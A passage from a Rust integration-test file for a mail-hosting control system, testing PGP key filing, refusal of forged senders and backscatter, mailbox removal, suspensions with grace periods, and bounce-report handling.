    const OTHER_KEY: &str = "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\n\
                             mAYEAAAAABK4BgQAAAAAEQ==\n\
                             -----END PGP PUBLIC KEY BLOCK-----\n";
    fix.mail("two", "attacker@example.invalid", TOKEN, OTHER_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let after: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    assert_eq!(after["mail_keys"], json!([key]), "the key was replaced");
    assert!(
        fix.sent().is_empty(),
        "a forged From is not answered: {}",
        fix.sent()
    );
}

/// The web form files a person's key under no mailbox; a mailed key takes the
/// account's name. They are the same mailbox, so the mailed key must not replace
/// the form's.
#[test]
fn a_mailed_key_does_not_replace_a_key_the_form_filed() {
    let fix = Fix::new("mail-key-form-first");
    fix.write_draft(
        TOKEN,
        &[
            ("username", "secretary"),
            ("whose", "person"),
            ("address_outside", ""),
        ],
    );
    fix.mail("one", "applicant@example.invalid", TOKEN, GOOD_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    // Re-file the key the way the web form does: under no mailbox.
    let path = fix.dir.join("store/drafts").join(format!("{TOKEN}.json"));
    let mut draft: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    draft["mail_keys"][0]["mailbox"] = json!("");
    std::fs::write(&path, serde_json::to_vec_pretty(&draft).unwrap()).unwrap();
    let key = draft["mail_keys"][0].clone();

    const OTHER_KEY: &str = "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\n\
                             mAYEAAAAABK4BgQAAAAAEQ==\n\
                             -----END PGP PUBLIC KEY BLOCK-----\n";
    fix.mail("two", "attacker@example.invalid", TOKEN, OTHER_KEY);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let after: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    assert_eq!(
        after["mail_keys"],
        json!([key]),
        "the form's key was replaced"
    );
    assert!(
        fix.sent().is_empty(),
        "a draft with no recorded address answers no-one: {}",
        fix.sent()
    );
}

/// One collision does not take the message's other blocks with it: a mailbox
/// with no key yet still gets the key, and the reply names only the refused one.
#[test]
fn a_colliding_block_does_not_discard_the_others() {
    let fix = Fix::new("mail-key-partition");
    fix.write_draft(
        TOKEN,
        &[
            ("whose", "body"),
            ("body_domain", "parish.example"),
            ("body_account_names", "secretary\nhall"),
            ("address_outside", "applicant@example.invalid"),
        ],
    );
    fix.mail(
        "one",
        "applicant@example.invalid",
        TOKEN,
        &format!("secretary\n{GOOD_KEY}"),
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    const HALL_KEY: &str = "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\n\
                            mAYEAAAAABK4BgQAAAAAEQ==\n\
                            -----END PGP PUBLIC KEY BLOCK-----\n";
    fix.mail(
        "two",
        "applicant@example.invalid",
        TOKEN,
        &format!("secretary\n{GOOD_KEY}\nhall\n{HALL_KEY}"),
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let after: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    let names: Vec<&str> = after["mail_keys"]
        .as_array()
        .unwrap()
        .iter()
        .map(|k| k["mailbox"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["secretary", "hall"], "the fresh block was filed");
    assert!(
        fix.sent().contains("A key for secretary is already filed"),
        "the reply names the refused mailbox: {}",
        fix.sent()
    );
}

/// A mailed key files whatever the From header carries, display name or not:
/// the token authorises it, not the sender.
#[test]
fn a_mailed_key_from_the_recorded_address_is_filed() {
    let fix = Fix::new("mail-key-right-sender");
    fix.write_draft(
        TOKEN,
        &[
            ("username", "secretary"),
            ("whose", "person"),
            ("address_outside", "applicant@example.invalid"),
        ],
    );
    fix.mail(
        "one",
        "Applicant <applicant@example.invalid>",
        TOKEN,
        GOOD_KEY,
    );

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let draft: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    assert_eq!(draft["mail_keys"][0]["mailbox"], "secretary");
    assert!(
        !draft["mail_keys"][0]["fingerprint"]
            .as_str()
            .unwrap_or_default()
            .is_empty(),
        "{draft}"
    );
    assert!(fix.sent().is_empty(), "{}", fix.sent());
}

/// A body with more than one mailbox and an unlabelled block is refused, and
/// the reply names the mailboxes the message failed to label.
#[test]
fn an_unlabelled_key_for_two_mailboxes_is_refused_by_name() {
    let fix = Fix::new("mail-unlabelled");
    fix.write_draft(
        TOKEN,
        &[
            ("whose", "body"),
            ("body_domain", "parish.example"),
            ("body_account_names", "secretary\nhall"),
            ("address_outside", "applicant@example.invalid"),
        ],
    );
    fix.mail("one", "applicant@example.invalid", TOKEN, GOOD_KEY);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let sent = fix.sent();
    assert!(sent.contains("secretary"), "{sent}");
    assert!(sent.contains("hall"), "{sent}");
    let draft: Value = serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    assert!(
        draft["mail_keys"].as_array().is_none_or(|k| k.is_empty()),
        "nothing was filed: {draft}"
    );
}

/// A token that no longer resolves is dropped: it names no live draft, so there
/// is no address the platform can answer, and a forged From must not turn the
/// address into a backscatter source. No draft is created.
#[test]
fn a_key_for_a_dead_token_is_dropped_without_a_reply() {
    let fix = Fix::new("mail-dead-token");
    fix.mail("one", "applicant@example.invalid", OTHER_TOKEN, GOOD_KEY);
    fix.mail("two", "victim@example.org", OTHER_TOKEN, GOOD_KEY);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let drafts: Vec<String> = fix
        .names("drafts")
        .into_iter()
        .filter(|n| n.ends_with(".json"))
        .collect();
    assert!(drafts.is_empty(), "a mail creates no draft: {drafts:?}");
    assert!(fix.sent().is_empty(), "nothing to answer:\n{}", fix.sent());
    assert!(fix.names("mail/new").is_empty());
}

/// A message that carries a key block but no token is dropped unanswered: the
/// reply address is whatever its sender wrote, so answering it is backscatter.
#[test]
fn a_key_block_with_no_token_is_not_answered() {
    let fix = Fix::new("mail-no-token");
    fix.mail("one", "victim@example.org", "no token here", GOOD_KEY);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.sent().is_empty(), "{}", fix.sent());
    assert!(
        fix.names("mail/new").is_empty(),
        "the message is still drained"
    );
}

/// Distinct forged From values are the exploit's lever. With no token in the
/// message there is no draft behind it, so none of them produces mail.
#[test]
fn forged_from_values_produce_no_mail() {
    let fix = Fix::new("mail-forged-from");
    for n in 0..3 {
        fix.mail(
            &format!("m{n}"),
            &format!("victim-{n}@example.org"),
            "hello",
            GOOD_KEY,
        );
    }

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.sent().is_empty(),
        "a forged From was answered: {}",
        fix.sent()
    );
    assert!(fix.names("mail/new").is_empty());
}

/// A message with no key block is not answered at all.
#[test]
fn mail_without_a_key_block_is_not_answered() {
    let fix = Fix::new("mail-no-key");
    fix.mail("one", "applicant@example.invalid", TOKEN, "hello");

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.sent().is_empty(), "{}", fix.sent());
    assert!(fix.names("mail/new").is_empty());
}

/// A TXT answer without the record's marker is not the record: an unrelated
/// string at the SPF, DKIM or DMARC name is an outage.
#[test]
fn a_txt_without_its_marker_is_an_outage() {
    for unmarked in ["SPF", "DKIM", "DMARC"] {
        let fix = Fix::new(&format!("group-dns-unmarked-{unmarked}"));
        fix.resolver_with(None, Some(unmarked));
        fix.file_group(
            "parish.example",
            "parish-secretary",
            &[("secretary", "parish-secretary")],
            &["parish-secretary"],
            None,
        );
        let out = fix.drain();
        assert!(out.status.success(), "{unmarked}: {}", body(&out));
        assert_eq!(
            fix.sent()
                .matches("Subject: The DNS records for parish.example are not resolving")
                .count(),
            1,
            "an unmarked {unmarked} answer was not reported:\n{}",
            fix.sent()
        );
    }
}

/// A forge outage does not stop the rest of the body: every account and table
/// line is made first, and the publish is retried from the intent next pass.
#[test]
fn a_forge_outage_still_makes_every_mailbox() {
    let fix = Fix::new("group-publish-fails");
    fix.publish_fails();
    let mut record = fix.filed_body("warden");
    record["answers"]["body_addresses"] = json!("secretary: own\noffice: own");
    record["answers"]["body_account_names"] = json!("parish-secretary\nparish-office");
    record["mail_keys"] = json!([
        {
            "mailbox": "parish-secretary",
            "fingerprint": "1111 2222 3333 4444",
            "material": "-----BEGIN PGP PUBLIC KEY BLOCK-----\nxx\n-----END PGP PUBLIC KEY BLOCK-----",
            "verdict": "works"
        },
        {
            "mailbox": "parish-office",
            "fingerprint": "5555 6666 7777 8888",
            "material": "-----BEGIN PGP PUBLIC KEY BLOCK-----\nyy\n-----END PGP PUBLIC KEY BLOCK-----",
            "verdict": "works"
        }
    ]);
    fix.rewrite_record(&record);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "warden");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let passwd = fix.passwd_file();
    assert!(passwd.contains("parish-secretary:"), "{passwd}");
    assert!(passwd.contains("parish-office:"), "{passwd}");
    let virtuals = fix.table("virtuals");
    for address in ["secretary", "office"] {
        assert!(
            virtuals.contains(&format!("{address}@parish.example: parish-")),
            "{virtuals}"
        );
    }
    assert!(
        fix.dir
            .join("store/accounts/parish-office/account.json")
            .exists(),
        "the later mailbox was made"
    );
    assert!(
        fix.failed_note().contains("publish-mail-key.sh"),
        "{}",
        fix.failed_note()
    );
    assert!(!fix.intents().is_empty(), "the intent waits for the retry");
}

/// Removing a mailbox takes its account, key and every entry pointing at it,
/// and leaves the group's paid-until date and every other account byte for
/// byte. The closed name is held for ninety days.
#[test]
fn removing_a_mailbox_takes_exactly_its_account_and_entries() {
    let fix = Fix::new("group-remove-mailbox");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[
            ("secretary", "parish-secretary"),
            ("office", "parish-office"),
            ("desk", "parish-office"),
        ],
        &["parish-secretary", "parish-office"],
        None,
    );
    assert!(fix.drain().status.success());
    // The group's renewal date is the group's: set one and make sure removal
    // does not move it.
    let mut group: Value =
        serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    group["payment"]["paid_until"] = json!("2027-03-01T00:00:00Z");
    std::fs::write(
        fix.dir.join("store/groups/parish.example/group.json"),
        serde_json::to_vec_pretty(&group).unwrap(),
    )
    .unwrap();
    let other = fix.read("accounts/parish-secretary/account.json");

    fix.file_address("parish.example", "remove", "", "parish-office", None, None);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    assert!(!fix.journal().contains("\"failed\""), "{}", fix.journal());

    assert!(
        !fix.passwd_file().contains("parish-office:"),
        "{}",
        fix.passwd_file()
    );
    assert!(
        !fix.dir.join("store/accounts/parish-office").exists(),
        "the account record stayed"
    );
    // The published key and the box keyring entry go with the account, as
    // delete_account does, so a name reused after the hold can publish again.
    assert!(
        !fix.dir.join("keyring/parish-office.asc").exists(),
        "the box keyring entry stayed"
    );
    assert!(
        fix.scripts_log()
            .contains("publish-mail-key.sh --remove parish-office"),
        "the published key was not removed: {}",
        fix.scripts_log()
    );
    let virtuals = fix.table("virtuals");
    assert!(
        !virtuals.contains("office@parish.example") && !virtuals.contains("desk@parish.example"),
        "an entry was left pointing at the removed mailbox: {virtuals}"
    );
    assert!(
        virtuals.contains("secretary@parish.example: parish-secretary"),
        "{virtuals}"
    );

    let after: Value = serde_json::from_str(&fix.read("groups/parish.example/group.json")).unwrap();
    assert_eq!(after["accounts"], json!(["parish-secretary"]));
    assert_eq!(
        after["payment"]["paid_until"], "2027-03-01T00:00:00Z",
        "the group's renewal date moved"
    );
    assert_eq!(
        fix.read("accounts/parish-secretary/account.json"),
        other,
        "another account changed"
    );
    assert_eq!(fix.names("holds"), vec!["parish-office.json"]);
    assert!(fix.scripts_log().contains("delete-user.sh parish-office"));
}

/// A failed unpublish is not lost: the pass removed the group member, its
/// record and its box account before the script failed, so the retry finds the
/// hold and repeats the close steps instead of settling over a published key.
#[test]
fn a_failed_unpublish_is_retried_after_the_account_has_gone() {
    let fix = Fix::new("group-remove-unpublish-retry");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[
            ("secretary", "parish-secretary"),
            ("office", "parish-office"),
        ],
        &["parish-secretary", "parish-office"],
        None,
    );
    assert!(fix.drain().status.success());
    let keyring = fix.dir.join("keyring/parish-office.asc");
    assert!(keyring.exists());

    fix.publish_fails();
    fix.file_address("parish.example", "remove", "", "parish-office", None, None);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(fix.intents().len(), 1, "the intent waits for the retry");
    assert!(
        !fix.passwd_file().contains("parish-office:"),
        "{}",
        fix.passwd_file()
    );
    assert!(!fix.dir.join("store/accounts/parish-office").exists());
    assert!(
        keyring.exists(),
        "the keyring entry stays while the unpublish has failed"
    );
    assert_eq!(fix.names("holds"), vec!["parish-office.json"]);

    // The forge works again. The retry must repeat the cleanup that the first
    // pass began after the record and the account had already gone.
    let log = fix.path("scripts.log");
    fix.script(
        "publish-mail-key.sh",
        &format!("#!/bin/sh\necho \"publish-mail-key.sh $*\" >> '{log}'\n"),
    );
    fix.age_failures();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    assert!(
        !keyring.exists(),
        "the retry settled without removing the keyring entry"
    );
    assert_eq!(
        fix.scripts_log()
            .matches("publish-mail-key.sh --remove parish-office")
            .count(),
        2,
        "the unpublish was not retried: {}",
        fix.scripts_log()
    );
}

/// A valid signature does not cover a swapped mail key: the material is hashed
/// into the payload, so changing it while keeping `sig` is refused and nothing
/// is installed or published.
#[test]
fn a_swapped_mail_key_is_refused() {
    let fix = Fix::new("group-address-key-swap");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[("secretary", "parish-secretary")],
        &["parish-secretary"],
        None,
    );
    assert!(fix.drain().status.success());

    let id = fix.file_address(
        "parish.example",
        "add-mailbox",
        "office",
        "parish-office",
        Some(GOOD_KEY),
        None,
    );
    let mut filed: Value = serde_json::from_str(&fix.read(&format!("intents/{id}.json"))).unwrap();
    filed["mail_key"]["material"] =
        json!("-----BEGIN PGP PUBLIC KEY BLOCK-----\nattacker\n-----END PGP PUBLIC KEY BLOCK-----");
    std::fs::write(
        fix.dir.join("store/intents").join(format!("{id}.json")),
        serde_json::to_vec_pretty(&filed).unwrap(),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(fix.intents(), vec![format!("{id}.json")]);
    assert!(
        fix.failed_note().contains("signature does not verify"),
        "{}",
        fix.failed_note()
    );
    assert!(
        !fix.dir.join("keyring/parish-office.asc").exists(),
        "the swapped key reached the keyring"
    );
    assert!(!fix.passwd_file().contains("parish-office:"));
}

/// A hold that has run out no longer blocks the name, once the account record
/// has gone with the removal.
#[test]
fn an_expired_hold_releases_the_name() {
    let fix = Fix::new("group-hold-expired");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[
            ("secretary", "parish-secretary"),
            ("office", "parish-office"),
        ],
        &["parish-secretary", "parish-office"],
        None,
    );
    assert!(fix.drain().status.success());
    fix.file_address("parish.example", "remove", "", "parish-office", None, None);
    assert!(fix.drain().status.success());
    assert!(!fix.dir.join("store/accounts/parish-office").exists());
    assert_eq!(fix.names("holds"), vec!["parish-office.json"]);

    std::fs::write(
        fix.dir.join("store/holds/parish-office.json"),
        br#"{"username":"parish-office","until":"2020-01-01T00:00:00Z"}"#,
    )
    .unwrap();
    fix.file_address(
        "parish.example",
        "add-mailbox",
        "desk",
        "parish-office",
        Some(GOOD_KEY),
        None,
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!fix.journal().contains("\"failed\""), "{}", fix.journal());
    assert!(fix.passwd_file().contains("parish-office:"));
    assert!(fix.dir.join("store/accounts/parish-office").exists());
    assert!(fix
        .table("virtuals")
        .contains("desk@parish.example: parish-office"));
}

/// Closing a group mailbox unpublishes its key and drops its box keyring entry,
/// so a name reused after the hold with a different key publishes rather than
/// meeting a published key that refuses to be replaced.
#[test]
fn a_reused_group_mailbox_name_publishes_a_different_key() {
    const OTHER_KEY: &str = "-----BEGIN PGP PUBLIC KEY BLOCK-----\n\n\
                             mAYEAAAAABK4BgQAAAAAEQ==\n\
                             -----END PGP PUBLIC KEY BLOCK-----\n";
    let fix = Fix::new("group-remove-reuse");
    fix.file_group(
        "parish.example",
        "parish-secretary",
        &[
            ("secretary", "parish-secretary"),
            ("office", "parish-office"),
        ],
        &["parish-secretary", "parish-office"],
        None,
    );
    assert!(fix.drain().status.success());
    assert!(fix.dir.join("keyring/parish-office.asc").exists());

    fix.file_address("parish.example", "remove", "", "parish-office", None, None);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    // The old key went from both sets, which is what lets the name publish again.
    assert!(
        fix.scripts_log()
            .contains("publish-mail-key.sh --remove parish-office"),
        "the published key was not removed: {}",
        fix.scripts_log()
    );
    assert!(
        !fix.dir.join("keyring/parish-office.asc").exists(),
        "the box keyring entry stayed"
    );

    // The hold ends, as it would after ninety days.
    std::fs::write(
        fix.dir.join("store/holds/parish-office.json"),
        br#"{"username":"parish-office","until":"2020-01-01T00:00:00Z"}"#,
    )
    .unwrap();

    // A person application reuses the name with a different mail key.
    let mut record = fix.filed_with(
        "parish-office",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    record["mail_keys"] = json!([{
        "mailbox": "",
        "fingerprint": "5555 6666 7777 8888",
        "material": OTHER_KEY,
        "verdict": "works",
    }]);
    fix.rewrite_record(&record);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "parish-office");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    assert!(!fix.journal().contains("\"failed\""), "{}", fix.journal());
    assert!(
        fix.scripts_log()
            .contains("publish-mail-key.sh parish-office"),
        "the reused name was not published: {}",
        fix.scripts_log()
    );
    let keyring =
        std::fs::read_to_string(fix.dir.join("keyring/parish-office.asc")).unwrap_or_default();
    assert_eq!(
        keyring.trim(),
        OTHER_KEY.trim(),
        "the keyring still serves the old key"
    );
}

/// A suspension records the reason where the account page reads it, stops the
/// three access paths through the shared lapse script, and sends one notice that
/// names the reason and how to answer it. Running it twice sends one notice.
#[test]
fn a_suspension_records_the_reason_and_sends_one_notice() {
    let fix = Fix::new("suspend-notice");
    let _token = approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));

    let account = fix.account("secretary");
    assert_eq!(account["state"], json!("suspended"), "{account}");
    assert_eq!(account["suspension_reason"], json!(reason), "{account}");
    assert!(
        fix.scripts_log().contains("lapse-user.sh secretary"),
        "the access paths stop through the shared script: {}",
        fix.scripts_log()
    );
    let sent = fix.sent();
    assert!(sent.contains(reason), "the notice names the reason: {sent}");
    assert!(
        sent.contains("admin@kyriakon.net") && sent.contains("answer"),
        "the notice says how to answer: {sent}"
    );
    let notices = fix.read("accounts/secretary/notices.jsonl");
    assert_eq!(
        notices.matches("account.suspended").count(),
        1,
        "one notice: {notices}"
    );

    // The same transition twice sends one notice and leaves the account as it is.
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(fix.account("secretary")["state"], json!("suspended"));
    assert_eq!(
        fix.read("accounts/secretary/notices.jsonl")
            .matches("account.suspended")
            .count(),
        1,
        "still one notice"
    );
}

/// A suspension starts the same forty-day grace as a lapse, journals itself, and
/// its final week sends the suspension's own notice naming the reason and how to
/// answer. `resume` brings the account back and clears the clock.
#[test]
fn a_suspension_starts_the_grace_and_resume_clears_it() {
    let fix = Fix::new("suspend-grace");
    let _token = approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));

    let account = fix.account("secretary");
    assert_eq!(account["state"], json!("suspended"), "{account}");
    assert_eq!(
        account["grace_until"],
        json!(kyriakon_control_core::util::date_after_days(40)),
        "the suspension promises a grace, so it starts the same one: {account}"
    );
    assert!(
        fix.journal().contains("suspend-secretary-"),
        "{}",
        fix.journal()
    );
    assert!(
        fix.journal().contains("\"applying\""),
        "the suspension journals before it acts: {}",
        fix.journal()
    );

    // The final week: the suspension's own notice, naming the reason and the
    // way to answer, and not the payment lapse's words.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(6));
    std::fs::write(
        fix.dir.join("store/accounts/secretary/account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();
    assert!(fix.drain().status.success());
    let notices = fix.read("accounts/secretary/notices.jsonl");
    assert_eq!(
        notices.matches("account.suspended.final").count(),
        1,
        "{notices}"
    );
    assert!(notices.contains(reason), "the reason again: {notices}");
    assert!(
        fix.sent().contains("admin@kyriakon.net"),
        "how to answer: {}",
        fix.sent()
    );
    assert!(
        !notices.contains("will be deleted in seven days"),
        "the payment lapse's final notice is not the suspension's: {notices}"
    );

    // Resume: the access paths come back, the state is active, and the reason
    // and grace are gone.
    let out = fix.ctl(&["resume", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    let account = fix.account("secretary");
    assert_eq!(account["state"], json!("active"), "{account}");
    assert!(account.get("suspension_reason").is_none(), "{account}");
    assert!(account.get("grace_until").is_none(), "{account}");
    assert!(
        fix.scripts_log()
            .contains("lapse-user.sh --restore secretary"),
        "{}",
        fix.scripts_log()
    );
    assert!(
        fix.journal().contains("resume-secretary-"),
        "{}",
        fix.journal()
    );

    // A resumed account is not deleted on the old clock.
    assert!(fix.drain().status.success());
    assert!(fix.dir.join("store/accounts/secretary").exists());

    // A suspension left unanswered runs out. The notice goes at the deadline,
    // and because this is its first send for this reason the clock moves out
    // the seven days it promises rather than deleting the same pass.
    let out = fix.ctl(&[
        "suspend",
        "secretary",
        "--reason",
        "a second, unanswered suspension",
    ]);
    assert!(out.status.success(), "{}", body(&out));
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(0));
    std::fs::write(
        fix.dir.join("store/accounts/secretary/account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.dir.join("store/accounts/secretary").exists(), "{out:?}");
    assert_eq!(
        fix.account("secretary")["grace_until"],
        json!(kyriakon_control_core::util::date_after_days(7)),
        "the suspended notice sent at the deadline gets its seven days"
    );
    assert!(
        !fix.scripts_log().contains("delete-user.sh secretary"),
        "{}",
        fix.scripts_log()
    );

    // The next deadline deletes, because the notice is already recorded.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    std::fs::write(
        fix.dir.join("store/accounts/secretary/account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "the suspended account's grace ended and it was not deleted"
    );
    assert!(
        fix.journal().contains("delete-secretary-"),
        "{}",
        fix.journal()
    );
}

/// The last notice an account recorded: the address it went to and the
/// Message-ID it left with, which are the two facts a DSN carries. The bounce
/// fixture uses them so a test writes the report the receiving host would have
/// written.
fn last_notice(fix: &Fix, username: &str) -> (String, String) {
    let text = fix.read(&format!("accounts/{username}/notices.jsonl"));
    let notice: Value =
        serde_json::from_str(text.lines().last().expect("a notice line")).expect("a notice object");
    (
        notice["to"].as_str().unwrap().to_string(),
        notice["id"].as_str().unwrap().to_string(),
    )
}

/// A hard bounce at the only address an account holds is recorded, and the
/// operator's `notice stop` holds the grace clock: the expired grace does not
/// delete it, the notice line records the failure, and `notice resend` clears
/// the stop and restarts the forty days. Without the resend the same record and
/// date would be deleted, which the last assertion drives.
#[test]
fn a_hard_bounced_notice_stops_the_grace_and_the_resend_restarts_it() {
    let fix = Fix::new("bounce-stop");
    approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    let (to, id) = last_notice(&fix, "secretary");
    fix.bounce("dsn-1", "5.1.1", &to, &id);
    // The pass that records the report comes first; the hold is the operator's
    // decision on that evidence.
    assert!(fix.drain().status.success());
    let out = fix.ctl(&["notice", "stop", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));

    // The clock has run out. With a reachable address this pass deletes.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    fix.write_account("secretary", &account);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.dir.join("store/accounts/secretary").exists(),
        "a hard bounce at the only address deleted the account unseen"
    );
    assert!(
        !fix.journal().contains("delete-secretary-"),
        "the deletion transition ran: {}",
        fix.journal()
    );
    // The failure is on the notice line, and the spool has been read.
    let notices = fix.read("accounts/secretary/notices.jsonl");
    assert!(
        notices.contains("\"delivery\":{\"status\":\"5.1.1\""),
        "the report was not recorded: {notices}"
    );
    assert!(
        fix.names("bounce/new").is_empty(),
        "the spool was not drained: {:?}",
        fix.names("bounce/new")
    );
    // The stop is latched on the account, not only derived from the file, and
    // the operator is told once through the journal-deduped alert.
    let held = fix.account("secretary");
    assert_eq!(
        held["notice_stopped"]["status"],
        json!("5.1.1"),
        "the clock was not stopped: {held}"
    );
    assert!(
        fix.journal().contains("notice-secretary"),
        "the stop was not journalled: {}",
        fix.journal()
    );
    assert!(
        fix.sent().contains("no lifecycle notice reached secretary"),
        "the operator was not told: {}",
        fix.sent()
    );
    let out = fix.ctl(&["show", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        body(&out).contains("notice   stopped"),
        "the console does not show the stop: {}",
        body(&out)
    );
    assert!(
        body(&out).contains(&to),
        "the console does not name the failed address: {}",
        body(&out)
    );

    // A later automatic notice that is also not delivered must not restart the
    // clock: the day-six final notice appends an unmarked line, and the expired
    // date still does not delete while the stop is latched.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(6));
    fix.write_account("secretary", &account);
    assert!(fix.drain().status.success());
    assert!(
        fix.read("accounts/secretary/notices.jsonl")
            .contains("account.suspended.final"),
        "the day-six notice did not go out"
    );
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    fix.write_account("secretary", &account);
    assert!(fix.drain().status.success());
    assert!(
        fix.dir.join("store/accounts/secretary").exists(),
        "a later notice cleared the stop without a channel working"
    );

    // The console's resend is the way out: a fresh notice to a working address,
    // recorded, and a new grace of forty days from today. The address must be
    // persisted, or the day-33 notice goes back to the dead one.
    let out = fix.ctl(&[
        "notice",
        "resend",
        "secretary",
        "--to",
        "working@example.org",
    ]);
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(
        fix.account("secretary")["outside_address"],
        json!("working@example.org"),
        "the resend did not persist the working channel"
    );
    assert_eq!(
        fix.account("secretary")["grace_until"],
        json!(kyriakon_control_core::util::date_after_days(40)),
        "the resend did not restart the clock"
    );
    assert!(
        fix.account("secretary").get("notice_stopped").is_none(),
        "the resend did not clear the stop"
    );
    assert!(
        fix.sent().contains("notice re-sent"),
        "the resend sent nothing: {}",
        fix.sent()
    );
    assert!(
        fix.read("accounts/secretary/notices.jsonl")
            .matches("notice re-sent")
            .count()
            == 1,
        "the resend did not record its send"
    );

    // The stop is cleared by the new record: with the date moved back out of
    // the way, the ordinary deletion runs.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    fix.write_account("secretary", &account);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store/accounts/secretary").exists(),
        "the resend did not clear the stop"
    );
}

/// A delivery report is unauthenticated inbound mail: a member can quote their
/// own notice's Message-ID and forge one. The report is recorded and the
/// operator is told, but it does not hold the account; the expired grace still
/// deletes it.
#[test]
fn a_forged_delivery_report_does_not_stop_the_grace() {
    let fix = Fix::new("bounce-forged");
    approved_paid(&fix, "secretary", "cash");
    let reason = "Published material is outside the acceptable use policy.";
    let out = fix.ctl(&["suspend", "secretary", "--reason", reason]);
    assert!(out.status.success(), "{}", body(&out));
    let (to, id) = last_notice(&fix, "secretary");
    fix.bounce("dsn-forged", "5.1.1", &to, &id);

    // The final notice's week, then the end of the grace.
    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(6));
    fix.write_account("secretary", &account);
    assert!(fix.drain().status.success());
    let account = fix.account("secretary");
    assert!(
        account.get("notice_stopped").is_none(),
        "a forged report held the account: {account}"
    );
    assert!(
        fix.read("accounts/secretary/notices.jsonl")
            .contains("\"delivery\":{\"status\":\"5.1.1\""),
        "the report was not recorded as evidence"
    );
    assert!(
        fix.journal()
            .contains("a delivery report says no lifecycle notice reached secretary"),
        "the operator was not told: {}",
        fix.journal()
    );

    let mut account = fix.account("secretary");
    account["grace_until"] = json!(kyriakon_control_core::util::date_after_days(-1));
    fix.write_account("secretary", &account);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
